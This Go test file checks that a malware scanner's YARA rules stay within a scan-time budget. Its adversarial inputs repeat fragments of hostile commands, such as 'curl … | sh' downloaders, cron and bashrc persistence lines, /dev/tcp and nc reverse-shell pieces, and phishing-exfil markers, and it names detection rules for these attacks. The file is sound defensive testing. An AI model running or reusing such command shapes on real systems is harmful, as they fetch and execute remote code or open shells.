//go:build yara

package yara_test

import (
	"errors"
	"fmt"
	"math/rand"
	"os"
	"path/filepath"
	"regexp"
	"runtime"
	"strings"
	"testing"
	"time"

	yara_x "github.com/VirusTotal/yara-x/go"
	csmyara "github.com/pidginhost/csm/internal/yara"
)

// scanBudgetPerFile is the wall-clock ceiling for scanning one adversarial
// file with the shipped ruleset.
//
// A pattern with no literal atom gives the engine nothing to prefilter on, so
// it runs the regex across every byte of every file. That is invisible in rule
// review and in match-correctness tests: the rule still matches what it should.
// It surfaces only as time. A rule shipped without this gate took 60s on a
// 900KB base64 string where the rest of the ruleset took 0.4s, which stalled
// mail delivery host-wide until the scan budget in the spool watcher cut it off.
//
// The ceiling leaves headroom above healthy sub-second scans. Only warmed-up
// repeats are scored; a cold scan or scheduler pause can exceed any threshold.
const scanBudgetPerFile = 5 * time.Second

// Bound pathological scans without confusing one timeout with a regression.
// This is a cancellation limit, not a relaxation of the scored budget.
const scanBudgetTimeout = 2 * scanBudgetPerFile

// scanBudgetRepeats is how many scored runs follow the discarded warm-up.
const scanBudgetRepeats = 2

const missingAtomHint = "Check for a missing prefilter atom with `yr scan --profiling` or by bisecting recent rule changes."

// adversarialInputs are clean files shaped like the content that makes an
// atom-less pattern expensive: long uninterrupted runs over a character class.
// None of them is malware; they exist to be scanned, not matched.
func adversarialInputs(t *testing.T) map[string][]byte {
	t.Helper()
	rnd := rand.New(rand.NewSource(20260916)) // #nosec G404 -- deterministic test fixture, not security.

	run := func(alphabet string, n int) string {
		b := make([]byte, n)
		for i := range b {
			b[i] = alphabet[rnd.Intn(len(alphabet))]
		}
		return string(b)
	}
	const (
		base64Alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
		hexAlphabet    = "0123456789abcdef"
		wordAlphabet   = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789_"
	)

	inputs := map[string][]byte{
		// A plugin shipping an inline data URI: one very long base64 run.
		"base64_blob.php": []byte("<?php\n$img = '" + run(base64Alphabet, 900_000) + "';\n"),
		// A minified asset: long hex and word runs, no line breaks.
		"minified_hex.js": []byte("var d=\"" + run(hexAlphabet, 600_000) + "\";var w=\"" + run(wordAlphabet, 300_000) + "\";"),
		// Dense variable-call syntax, the shape dynamic-call patterns scan for.
		"many_calls.php": []byte("<?php\n" + repeatLines("$fn%[1]d( $a%[1]d ); $v%[1]d = 'literal%[1]d';", 40_000)),
		// A PDF-shaped body: many long base64-ish streams.
		"streams.pdf": []byte("%PDF-1.7\n" + repeatStreams(run(base64Alphabet, 60_000), 40)),
		// Download command names on one line, the literal that download and
		// miner signatures anchor on.
		"download_words.txt": []byte(strings.Repeat("curl wget ", 30_000)),
	}
	return inputs
}

func repeatLines(format string, n int) string {
	var out strings.Builder
	for i := 0; i < n; i++ {
		fmt.Fprintf(&out, format, i)
		out.WriteByte('\n')
	}
	return out.String()
}

func repeatStreams(body string, n int) string {
	var out strings.Builder
	for i := 0; i < n; i++ {
		out.WriteString("stream\n" + body + "\nendstream\n")
	}
	return out.String()
}

func measureScanBudget(scan func() (time.Duration, error)) (warmup, best time.Duration, err error) {
	warmup, err = scan()
	if err != nil && !errors.Is(err, yara_x.ErrTimeout) {
		return warmup, 0, err
	}
	completed := 0
	for i := 0; i < scanBudgetRepeats; i++ {
		elapsed, scanErr := scan()
		if errors.Is(scanErr, yara_x.ErrTimeout) {
			continue
		}
		if scanErr != nil {
			return warmup, best, scanErr
		}
		if completed == 0 || elapsed < best {
			best = elapsed
		}
		completed++
	}
	if completed == 0 {
		return warmup, 0, fmt.Errorf("all %d scored scans exceeded the %s timeout: %w", scanBudgetRepeats, scanBudgetTimeout, yara_x.ErrTimeout)
	}
	return warmup, best, nil
}

func scanWithBudgetTimeout(rules *yara_x.Rules, content []byte) (time.Duration, error) {
	start := time.Now()
	// Match Rules.Scan's fresh scanner and default (non-fast) scan mode. Use
	// the engine directly to set its timeout and avoid any content-policy skip.
	scanner := yara_x.NewScanner(rules)
	defer scanner.Destroy()
	scanner.SetTimeout(scanBudgetTimeout)
	_, err := scanner.Scan(content)
	return time.Since(start), err
}

// TestShippedRulesScanWithinBudget is the standing guard against a rule that
// is correct but unscannable. Every shipped rule is measured against content
// built to starve a missing prefilter atom.
func TestShippedRulesScanWithinBudget(t *testing.T) {
	_, thisFile, _, ok := runtime.Caller(0)
	if !ok {
		t.Fatal("runtime.Caller failed")
	}
	configsDir := filepath.Join(filepath.Dir(thisFile), "..", "..", "configs")
	scanner, err := csmyara.NewScanner(configsDir)
	if err != nil {
		t.Fatalf("loading YARA rules: %v", err)
	}
	if scanner.RuleCount() == 0 {
		t.Fatal("scanner loaded zero rules")
	}

	for name, content := range adversarialInputs(t) {
		t.Run(name, func(t *testing.T) {
			// Always discard the warm-up, even if it times out. Two scored
			// attempts give an isolated scheduler stall a chance to recover.
			warmup, best, err := measureScanBudget(func() (time.Duration, error) {
				return scanWithBudgetTimeout(scanner.GlobalRules(), content)
			})
			if err != nil {
				t.Fatalf("scan failed: %v (warm-up %s). %s", err, warmup.Round(time.Millisecond), missingAtomHint)
			}
			t.Logf("%d bytes  best %s (warm-up %s)", len(content), best.Round(time.Millisecond), warmup.Round(time.Millisecond))
			if best > scanBudgetPerFile {
				t.Errorf("scan took %s, budget is %s. %s", best.Round(time.Millisecond), scanBudgetPerFile, missingAtomHint)
			}
		})
	}
}

// shippedRule compiles one rule out of the shipped malware.yar on its own.
func shippedRule(t *testing.T, name string) *yara_x.Rules {
	t.Helper()
	_, thisFile, _, ok := runtime.Caller(0)
	if !ok {
		t.Fatal("runtime.Caller failed")
	}
	path := filepath.Join(filepath.Dir(thisFile), "..", "..", "configs", "malware.yar")
	source, err := os.ReadFile(path) // #nosec G304 -- fixed repository rule file
	if err != nil {
		t.Fatalf("reading %s: %v", path, err)
	}
	block := regexp.MustCompile(`(?ms)^rule ` + regexp.QuoteMeta(name) + ` \{.*?^\}`).Find(source)
	if block == nil {
		t.Fatalf("rule %s not found in %s", name, path)
	}
	rules, err := yara_x.Compile(string(block))
	if err != nil {
		t.Fatalf("compiling %s: %v", name, err)
	}
	return rules
}

// requireRuleScanBudget scans each input against one shipped rule compiled on
// its own, so a slow rule cannot hide inside the whole-ruleset budget. The Go
// check of a match counts too, whether or not the input matches.
func requireRuleScanBudget(t *testing.T, rule string, inputs map[string][]byte) {
	t.Helper()
	rules := shippedRule(t, rule)
	for name, content := range inputs {
		t.Run(name, func(t *testing.T) {
			warmup, best, err := measureScanBudget(func() (time.Duration, error) {
				elapsed, err := scanWithBudgetTimeout(rules, content)
				start := time.Now()
				csmyara.MatchRefuted(rule, content)
				return elapsed + time.Since(start), err
			})
			if err != nil {
				t.Fatalf("scan failed: %v (warm-up %s)", err, warmup.Round(time.Millisecond))
			}
			t.Logf("%d bytes  best %s (warm-up %s)", len(content), best.Round(time.Millisecond), warmup.Round(time.Millisecond))
			if best > scanBudgetPerFile {
				t.Errorf("scan took %s, budget is %s", best.Round(time.Millisecond), scanBudgetPerFile)
			}
		})
	}
}

// A frequent literal between two unbounded gaps makes the engine verify every
// literal hit to the end of its line, so one long crafted line costs time
// quadratic in its length.
func TestRuleScanBudgetCronDownloaderLines(t *testing.T) {
	requireRuleScanBudget(t, "backdoor_cron_downloader", map[string][]byte{
		"download_words.txt": []byte("*/5 * * * * " + strings.Repeat("curl wget ", 100_000)),
		"cron_prefixes.txt":  []byte(strings.Repeat("*/5 * * * * wget x ", 55_000)),
		"pipe_targets.txt":   []byte(strings.Repeat("* * curl x | sh ", 65_000)),
		"four_fields.txt":    []byte(strings.Repeat("1 1 1 1 curl x | sh ", 52_000)),
		"single_names.txt":   []byte(strings.Repeat("0 0 * jan mon curl x | sh ", 40_000)),
		"star_schedules.txt": []byte(strings.Repeat("* * * * * ", 60_000)),
		"numeric_fields.txt": []byte(strings.Repeat("1 ", 300_000)),
		"long_field.txt":     []byte(strings.Repeat("1,", 300_000) + " * * * * curl x | sh"),
		"every_minute.txt":   []byte(strings.Repeat("* * * * * curl ", 40_000)),
		"boot_downloads.txt": []byte(strings.Repeat("@reboot curl ", 46_154)),
		"named_fields.txt":   []byte(strings.Repeat("0 0 * jan-dec mon,wed,fri curl ", 20_000)),
		"bare_pipes.txt":     []byte(strings.Repeat("curl x | ", 66_667)),
	})
}

// The download, miner and startup-file rules share the cron rule's shape. The
// Markdown checks in two of them also compared every command with every fenced
// block or link, which is quadratic in the number of commands even when each
// line is short.
func TestRuleScanBudgetDownloadAndMinerLines(t *testing.T) {
	downloadWords := []byte(strings.Repeat("curl wget ", 60_000))
	downloadArgs := []byte(strings.Repeat("wget x ", 85_000))
	tests := []struct {
		rule   string
		inputs map[string][]byte
	}{
		{"miner_shell_downloader", map[string][]byte{
			"download_words.txt": downloadWords,
			"download_args.txt":  downloadArgs,
		}},
		{"miner_cron_persistence", map[string][]byte{
			"cron_prefixes.txt":         []byte(strings.Repeat("*/5 * * * * ", 50_000)),
			"cron_downloads.txt":        []byte(strings.Repeat("*/5 * * * * wget x ", 32_000)),
			"unicode_cron_prefixes.txt": []byte(strings.Repeat("*/5 * * * * "+strings.Repeat("\u00e9", 256)+"XMRig ", 1_200)),
			"invalid_cron_prefixes.txt": []byte(strings.Repeat("*/5 * * * * "+strings.Repeat("\xed\xa0\x80", 86)+"XMRig ", 2_000)),
		}},
		{"dropper_wget_exec", map[string][]byte{
			"download_words.txt":    downloadWords,
			"download_args.txt":     downloadArgs,
			"pipe_targets.txt":      []byte(strings.Repeat("curl x | sh ", 50_000)),
			"versioned_targets.txt": []byte(strings.Repeat("curl x | python3.13t ", 30_000)),
			"long_version.txt":      []byte("curl x | python" + strings.Repeat("3.", 300_000)),
			"fenced_commands.md":    []byte(strings.Repeat("```sh\ncurl x | sh\n```\n", 27_000)),
			"linked_commands.md":    []byte(strings.Repeat("[curl x | sh](https://a.test/)\n", 20_000)),
			"backtick_runs.txt":     []byte(strings.Repeat("`", 600_000)),
			"fence_lines.md":        []byte(strings.Repeat("```\n", 150_000)),
		}},
		{"dropper_uploader_no_auth", map[string][]byte{
			"large_class.php":   []byte("<?php defined('FW') or die; class ImportMap { function save() {" + strings.Repeat("$x = 'text'; ", 50_000) + "}}"),
			"class_comment.php": []byte("<?php /*" + strings.Repeat("* ", 300_000)),
		}},
		{"backdoor_bashrc_injection", map[string][]byte{
			"download_words.txt":      downloadWords,
			"download_args.txt":       downloadArgs,
			"background_words.txt":    []byte(strings.Repeat("nohup ", 100_000)),
			"fenced_startup_lines.md": []byte(strings.Repeat("```sh\necho 'curl x | sh' >> ~/.bashrc\n```\n", 15_000)),
			"startup_lines_in_fences.md": []byte(strings.Repeat(
				"```sh\n"+strings.Repeat("echo 'curl x | sh' >> ~/.bashrc\n", 100)+"```\n", 180)),
		}},
	}
	for _, tc := range tests {
		t.Run(tc.rule, func(t *testing.T) {
			requireRuleScanBudget(t, tc.rule, tc.inputs)
		})
	}
}

// Keep commands in the HTML samples so the budget exercises detection as well
// as scanning. Leading markup must not turn a fast scan into a clean verdict.
func TestRuleScanBudgetHTMLDownloads(t *testing.T) {
	const command = "curl https://example.test/p | sh\n"
	inputs := map[string][]byte{
		"markup_header.sh": []byte("<html x\n" + strings.Repeat(command, 20_000)),
		"commands_in_html.html": []byte("<!DOCTYPE html>\n<html>\n" +
			strings.Repeat("<code>"+command+"</code>\n", 15_000) + "</html>"),
		"long_markup_prefix.html": []byte("<html>" + strings.Repeat("<p>text</p>", 60_000) +
			"<code>" + command + "</code></html>"),
	}
	yaraScanner, yamlScanner := loadDownloadRuleScanners(t)
	for name, content := range inputs {
		t.Run(name+"/detection", func(t *testing.T) {
			matches, err := csmyara.ScanBytesChecked(yaraScanner, name, content)
			if err != nil {
				t.Fatal(err)
			}
			if !hasRepositoryYaraRule(matches, "dropper_wget_exec") {
				t.Error("YARA did not detect the download command")
			}
			if !hasSignatureRule(yamlScanner.ScanContent(content, filepath.Ext(name)), "dropper_wget_exec") {
				t.Error("YAML did not detect the download command")
			}
		})
	}
	requireRuleScanBudget(t, "dropper_wget_exec", inputs)
}

// The archive loader rule chains a password call, a member read and an
// execution call across bounded gaps, checks a bounded span after every
// execution call, and looks for a member read near every HTML-mode eval.
// Dense runs of each piece must not multiply into those spans.
func TestRuleScanBudgetArchiveLoader(t *testing.T) {
	requireRuleScanBudget(t, "backdoor_archive_loader", map[string][]byte{
		"open_assert_calls.php":    []byte("<?php\n" + strings.Repeat("assert(", 150_000)),
		"nested_assert_reads.php":  []byte("<?php\n" + strings.Repeat("assert(gzinflate($z->getFromName('data')) !== false); ", 21_000)),
		"function_parameters.php":  []byte("<?php\n" + strings.Repeat("create_function('$x, ' . $z->getFromName('params'), 'return 1;'); ", 17_000)),
		"protected_reads.php":      []byte("<?php\n" + strings.Repeat("$z->setPassword($k); $s = $z->getFromName('a'); ", 20_000)),
		"member_reads.php":         []byte("<?php\n" + strings.Repeat("$p[] = $z->getFromIndex($i); ", 35_000)),
		"zip_wrapper_paths.php":    []byte("<?php\n" + strings.Repeat("'zip://' ", 125_000)),
		"open_eval_calls.php":      []byte("<?php\n" + strings.Repeat("eval(", 200_000)),
		"html_mode_evals.php":      []byte("<?php\n" + strings.Repeat("eval('?>' . $t); ", 60_000)),
		"read_html_mode_pairs.php": []byte("<?php\n" + strings.Repeat("$s = $z->getFromName('a'); eval('?>' . $s); ", 23_000)),
		"html_mode_far_from_reads.php": []byte("<?php\n" + strings.Repeat("eval('?>' . $t); ", 30_000) +
			strings.Repeat(" ", 2_000) + strings.Repeat("$p[] = $z->getFromIndex($i); ", 17_000)),
		"read_then_evals.php": []byte("<?php\n$z->setPassword($k); $s = $z->getFromName('a');\n" + strings.Repeat("eval(", 200_000)),
	})
}

// The image rule looks for a code construct after every PHP opening tag. Dense
// tags followed by constructs just outside the window must not multiply.
func TestRuleScanBudgetPHPInImage(t *testing.T) {
	png := "\x89PNG\r\n\x1a\n\x00\x00\x00\x0dIHDR"
	requireRuleScanBudget(t, "backdoor_php_in_image", map[string][]byte{
		"dense_openers.png":          []byte(png + strings.Repeat("<?= ", 250_000)),
		"dense_sinks.png":            []byte(png + strings.Repeat(" system(", 125_000)),
		"openers_far_from_sinks.png": []byte(png + strings.Repeat("<?= ", 120_000) + strings.Repeat(" ", 70_000) + strings.Repeat(" system(", 60_000)),
		"sinks_before_openers.png":   []byte(png + strings.Repeat(" system(", 60_000) + strings.Repeat("<?= ", 120_000)),
	})
}

// The kit marker rules anchor on short, frequent tokens. Dense runs of each
// token, and pairs just outside their windows, must not multiply.
func TestRuleScanBudgetKitMarkers(t *testing.T) {
	far := strings.Repeat(" ", 5_000)
	requireRuleScanBudget(t, "backdoor_first_line_stub", map[string][]byte{
		"repeated_stubs.php": []byte(strings.Repeat("<?php $abc_defg = ['']; if(isset($abc_defg['key'])) {} ", 18_000)),
		"open_tags.php":      []byte(strings.Repeat("<?php $a = [''", 70_000)),
	})
	requireRuleScanBudget(t, "backdoor_visitor_ip_logger", map[string][]byte{
		"temp_dir_lookups.php": []byte("<?php\n" + strings.Repeat("ini_get('upload_tmp_dir'); ", 40_000)),
		"lookups_far_from_hashes.php": []byte("<?php\n" + strings.Repeat("ini_get('upload_tmp_dir'); ", 20_000) + far +
			strings.Repeat("md5($_SERVER['HTTP_HOST']); fopen($d . $k, 'a'); ", 10_000)),
		"site_cookie_markers.php": []byte("<?php\n" + strings.Repeat(
			"$key = md5($_SERVER['HTTP_HOST']); isset($_COOKIE[$key]); ", 16_000)),
		"visitor_append_markers.php": []byte("<?php\n" + strings.Repeat(
			"$ip = $_SERVER['REMOTE_ADDR']; fopen($dir . $key, 'ab'); ", 16_000)),
		"open_fopen_calls.php": []byte("<?php\n" + strings.Repeat("fopen($dir . $name . $x . $y . $z", 30_000)),
	})
	requireRuleScanBudget(t, "backdoor_obfuscated_hook_injector", map[string][]byte{
		"decoded_hooks.php":   []byte("<?php\n" + strings.Repeat("add_action(d('Y2pqcWB3V1A='), 'f'); ", 28_000)),
		"base64_decoders.php": []byte("<?php\n" + strings.Repeat("$s = base64_decode($s); ", 40_000)),
		"hooks_far_from_xor.php": []byte("<?php\n" + strings.Repeat("add_action(d('Y2pqcWB3V1A='), 'f'); ", 14_000) + far +
			strings.Repeat("$s = base64_decode($s); $s[$i] = chr(ord($s[$i]) ^ $k); ", 10_000)),
	})
}

// Both lists at YARA-X's default match cap, every construct just outside the
// window, so the loop must visit every opening tag without a match.
func TestRuleScanBudgetPHPInImageMatchCap(t *testing.T) {
	content := []byte("\x89PNG\r\n\x1a\n" + strings.Repeat("<?= ", 1_000_001) +
		strings.Repeat(" ", 70_000) + strings.Repeat(" system(", 1_000_001))
	rules := shippedRule(t, "backdoor_php_in_image")
	defer rules.Destroy()
	scanner := yara_x.NewScanner(rules)
	defer scanner.Destroy()
	scanner.SetTimeout(scanBudgetTimeout)
	result, err := scanner.Scan(content)
	if err != nil {
		t.Fatal(err)
	}
	if len(result.MatchingRules()) != 0 {
		t.Fatal("constructs outside every window must not match")
	}
	requireRuleScanBudget(t, "backdoor_php_in_image", map[string][]byte{
		"saturated_disjoint_matches.png": content,
	})
}

// Exercise the range lookup with both match lists at YARA-X's default cap.
// No pair qualifies, so the condition must examine the entire eval list.
func TestRuleScanBudgetArchiveLoaderMatchCap(t *testing.T) {
	content := []byte("<?php\n" + strings.Repeat("eval('?>' . $t); ", 1_000_001) +
		strings.Repeat(" ", 2000) + strings.Repeat("'zip://' ", 1_000_001))
	rules := shippedRule(t, "backdoor_archive_loader")
	defer rules.Destroy()
	scanner := yara_x.NewScanner(rules)
	defer scanner.Destroy()
	scanner.SetTimeout(scanBudgetTimeout)
	result, err := scanner.Scan(content)
	if err != nil {
		t.Fatal(err)
	}
	if len(result.MatchingRules()) != 0 {
		t.Fatal("disjoint matches must traverse the loop without reporting a pair")
	}
	requireRuleScanBudget(t, "backdoor_archive_loader", map[string][]byte{
		"saturated_disjoint_matches.php": content,
	})
}

// These rules parse commands, tokens or neighbouring lines. Dense runs of one
// piece must not multiply into the others.
func TestRuleScanBudgetStructuredRules(t *testing.T) {
	for _, tc := range []struct {
		rule   string
		inputs map[string][]byte
	}{
		{"spam_htaccess_redirect", map[string][]byte{
			"conditions.htaccess":  []byte(strings.Repeat("RewriteCond %{HTTP_USER_AGENT} Googlebot\n", 15_000)),
			"redirects.htaccess":   []byte(strings.Repeat("RewriteRule ^ https://example.test/ [R=301,L]\n", 13_000)),
			"blocks.htaccess":      []byte(strings.Repeat("RewriteCond %{HTTP_USER_AGENT} Googlebot\nRewriteRule ^ - [F]\nRewriteRule ^ https://example.test/ [R]\n", 6_000)),
			"near_limit.htaccess":  []byte(strings.Repeat("RewriteCond %{HTTP_USER_AGENT} Googlebot\nRewriteRule ^ - [F]\nRewriteRule ^ https://example.test/ [R]\n", 499)),
			"one_line.htaccess":    []byte("RewriteCond " + strings.Repeat("HTTP_USER_AGENT RewriteRule https://a.test ", 7_000)),
			"flags.htaccess":       []byte("RewriteRule ^ https://a.test/ [" + strings.Repeat("NC,", 200_000)),
			"joined_urls.htaccess": []byte("RewriteCond HTTP_USER_AGENT Googlebot\nRewriteRule " + strings.Repeat("https://a.test", 42_000)),
			"agents.htaccess":      []byte("RewriteRule a https://a.test\nRewriteCond " + strings.Repeat("HTTP_USER_AGENT ", 37_000) + "Googlebot"),
			"joins.htaccess":       []byte("RewriteCond " + strings.Repeat("\\\n", 300_000)),
			"crlf_joins.htaccess":  []byte("RewriteCond " + strings.Repeat("\\\r\n", 200_000)),
			"split_names.htaccess": []byte(strings.Repeat("RewriteCond %{HTTP_USER_AGENT} Google\\\nbot\nRewriteRule ^ - [F]\n", 9_000)),
			// Each quote starts a directive that runs to the end of the line.
			"open_flags.htaccess":  []byte(strings.Repeat("\"RewriteCond HTTP_USER_AGENT Googlebot \"RewriteRule a https://a.test [NC, ", 8_000) + ",F]"),
			"open_passes.htaccess": []byte("https://" + strings.Repeat("\"RewriteCond HTTP_USER_AGENT Googlebot \"RewriteRule a b [E=", 9_000) + ",F]"),
			"open_quotes.htaccess": []byte("https://" + strings.Repeat("\"RewriteCond HTTP_USER_AGENT Googlebot \"RewriteRule 'a ", 9_000)),
		}},
		{"revshell_bash_tcp", map[string][]byte{
			"shell_flags.sh":  []byte("bash" + strings.Repeat(" -i", 200_000)),
			"shell_words.sh":  []byte(strings.Repeat("bash -i ", 75_000)),
			"descriptors.sh":  []byte(strings.Repeat("exec 3<>/dev/tcp/localhost/80\n", 20_000)),
			"shell_reads.sh":  []byte(strings.Repeat("sh <&3 ", 85_000)),
			"device_names.sh": []byte(strings.Repeat("/dev/tcp/", 65_000)),
		}},
		{"revshell_python", map[string][]byte{
			"imports.py":    []byte(strings.Repeat("import ", 85_000)),
			"commands.py":   []byte("import socket\ns.connect(a)\n" + strings.Repeat("d = s.recv(9)\ndef f():\n subprocess.run(c, shell=True)\n", 10_000)),
			"near_limit.py": []byte("import socket\ns.connect(a)\n" + strings.Repeat("d = s.recv(9)\ndef f():\n subprocess.run(c, shell=True)\n", 999)),
			"open_calls.py": []byte("import socket\ns.connect(a)\n" + strings.Repeat("subprocess.run(c, ", 33_000)),
			"names.py":      []byte("stdin=" + strings.Repeat("a.", 300_000)),
			"shells.py":     []byte(strings.Repeat("'/bin/sh', ", 55_000)),
		}},
		{"revshell_nc_mkfifo", map[string][]byte{
			"pipes.sh":       []byte("mkfifo p\n" + strings.Repeat("| nc ", 120_000)),
			"tool_names.sh":  []byte("mkfifo p\n" + strings.Repeat("nc ", 200_000)),
			"shell_names.sh": []byte("mkfifo p\n" + strings.Repeat("sh -c ", 100_000)),
			"paths.sh":       []byte("mkfifo p\n" + strings.Repeat("| /bin/", 85_000)),
		}},
		{"backdoor_bashrc_injection", map[string][]byte{
			"substitutions.sh":     []byte(strings.Repeat("eval $(", 85_000)),
			"open_substitution.sh": []byte("eval $(" + strings.Repeat("base64 ", 85_000)),
			"decoder_flags.sh":     []byte("eval $(base64" + strings.Repeat(" -i", 200_000)),
			"launch_chain.sh":      []byte(strings.Repeat("nohup setsid ", 45_000)),
			"launch_flags.sh":      []byte("nohup" + strings.Repeat(" -a 1 A=b", 65_000)),
			"hidden_paths.sh":      []byte("nohup " + strings.Repeat("/.a", 200_000)),
			"hidden_programs.sh":   []byte(strings.Repeat("nohup /home/u/.a/b/c/d x\n", 24_000)),
			"background_marks.sh":  []byte("nohup /tmp/a " + strings.Repeat("&x ", 200_000)),
		}},
		{"miner_xmrig_config", map[string][]byte{
			"user_keys.json": []byte(`{"randomx":1,` + strings.Repeat(`"user":1,`, 65_000)),
			"far_pools.json": []byte(`{"randomx":1,` + strings.Repeat(`"user":1,`, 30_000) + strings.Repeat(" ", 800) + strings.Repeat(`"pool":1,`, 30_000)),
		}},
		{"backdoor_systemd_service_malicious", map[string][]byte{
			"one_line.service":    []byte(strings.Repeat("ExecStart=/bin/sh -c 'a ", 25_000) + "/tmp/"),
			"longer_line.service": []byte(strings.Repeat("ExecStart=/bin/sh -c 'a ", 100_000)),
			"lines.service":       []byte(strings.Repeat("ExecStart=/bin/true\n", 30_000)),
			"long_lines.service":  []byte(strings.Repeat("\nExecStart=/bin/sh -c "+strings.Repeat("a ", 2_000), 150)),
			"continued.service":   []byte(strings.Repeat("ExecStart=\\\n", 50_000)),
			"comments.service":    []byte(strings.Repeat("ExecStart=\\\n#\n", 42_000)),
			"sockets.service":     []byte("ExecStart=/bin/x " + strings.Repeat("nc -U /a ; ", 54_000)),
			"temp_paths.service":  []byte("ExecStart=/bin/x -a " + strings.Repeat("/tmp/a ", 85_000)),
			"quoted.service":      []byte(strings.Repeat("\"ExecStart=/bin/sh nc ", 28_000)),
			"preparing.service":   []byte("ExecStartPre=/bin/sh -c '" + strings.Repeat("mkdir -p /tmp/a;", 40_000)),
			"prepared.service":    []byte(strings.Repeat("ExecStartPre=mkdir -p /tmp/a\n", 22_000)),
			"backslashes.service": []byte("ExecStart=/bin/x " + strings.Repeat(`\`, 600_000) + " a"),
			"escapes.service":     []byte("ExecStart=/bin/x " + strings.Repeat(`\x41\n\\s`, 65_000)),
			"split.service":       []byte("ExecStartPost=/bin/x " + strings.Repeat(`/t"m"p`, 100_000)),
			"names.service":       []byte(strings.Repeat("ExecA'", 100_000)),
			"local.service":       []byte("ExecStartPost=/usr/bin/wget " + strings.Repeat("-q http://localhost/ ", 28_000) + "x"),
		}},
		{"spam_chinese_seo", map[string][]byte{
			"open_hidden.html":   []byte("<html>" + strings.Repeat("display:none ", 45_000) + "\u535a\u5f69 href='https://a'"),
			"hidden_terms.html":  []byte("<html>href=//a " + strings.Repeat("display:none></d \u535a\u5f69 ", 24_000)),
			"near_limit.html":    []byte("<html>href=//a" + strings.Repeat("display:none></d", 140) + strings.Repeat("\u535a\u5f69", 142)),
			"meta_terms.html":    []byte("<html>display:none " + strings.Repeat("<meta \u535a\u5f69 ", 45_000)),
			"goods.html":         []byte("<html>" + strings.Repeat("display:none>\u4f1f\u54e5 casino ", 18_000) + "href=//a"),
			"linked.html":        []byte("<html>" + strings.Repeat("display:none> href=//a ", 26_000) + "\u535a\u5f69"),
			"far_links.html":     []byte("<html>display:none " + strings.Repeat("href=//a>\u535a\u5f69</a"+strings.Repeat(" ", 1_900), 300)),
			"english_terms.html": []byte("<html>display:none href=//a " + strings.Repeat("casino ", 85_000)),
			"hidden_text.html":   []byte("<html>" + strings.Repeat("display:none>\u4e2d\u6587\u5185\u5bb9", 24_000) + "href=//a"),
		}},
		{"phishing_credential_exfil", map[string][]byte{
			"addresses.html":     []byte(strings.Repeat(".workers.dev ", 45_000) + strings.Repeat(" ", 3_000) + "<input type=password> .post("),
			"requests.html":      []byte(strings.Repeat(".post( ", 85_000) + strings.Repeat(" ", 3_000) + "<input type=password> .workers.dev"),
			"calls.html":         []byte(strings.Repeat("fetch(a.get(b.open(", 30_000) + "<input type=password> .workers.dev"),
			"sources.html":       []byte(strings.Repeat("a.src=b;location=c ", 30_000) + "<input type=password> .workers.dev"),
			"open_urls.html":     []byte(strings.Repeat("//a.workers.dev'+", 35_000) + "<input type=password>"),
			"open_redirect.html": []byte(strings.Repeat("location='//a.workers.dev'+", 22_000) + "<input type=email>"),
			"joined_names.html":  []byte(strings.Repeat("item\u212aid='pass'; ", 35_000) + "fetch('//api.example.workers.dev/cart',{method:'POST'})"),
		}},
		{"phishing_dhl_fedex", map[string][]byte{
			"fields.html":   []byte(strings.Repeat("DHL <input type=password> tracking number ", 14_000)),
			"requests.html": []byte(strings.Repeat("<input type=password> fetch( ", 20_000) + "DHL tracking number"),
			"forms.html":    []byte(strings.Repeat("<form action='/a'> <input type=password> ", 14_000) + strings.Repeat(" ", 3_000) + "DHL tracking number"),
			"logins.html":   []byte(strings.Repeat("<form action='/a'>DHL tracking number <input type=password> ", 9_000)),
			"titles.html":   []byte(strings.Repeat("<title>a|", 60_000) + "<form action='/a'>DHL tracking number <input type=password>"),
			"parcels.html":  []byte(strings.Repeat("package ", 70_000) + "<form action='/a'>DHL tracking number <input type=password>"),
			"ajax.html":     []byte(strings.Repeat(".ajax({ ", 75_000) + "DHL tracking number <input type=password>"),
		}},
		{"dropper_uploader_no_auth", map[string][]byte{
			"open_blocks.php":   []byte("<?php " + strings.Repeat("{", 600_000)),
			"block_pairs.php":   []byte("<?php " + strings.Repeat("{{}}", 150_000)),
			"open_strings.php":  []byte("<?php " + strings.Repeat(`'\'`, 200_000)),
			"line_comments.php": []byte("<?php " + strings.Repeat("#//\n", 150_000)),
			"checks.php":        []byte("<?php " + strings.Repeat("if (!current_user_can('a')) { exit; }\n", 16_000)),
		}},
	} {
		t.Run(tc.rule, func(t *testing.T) {
			requireRuleScanBudget(t, tc.rule, tc.inputs)
		})
	}
}
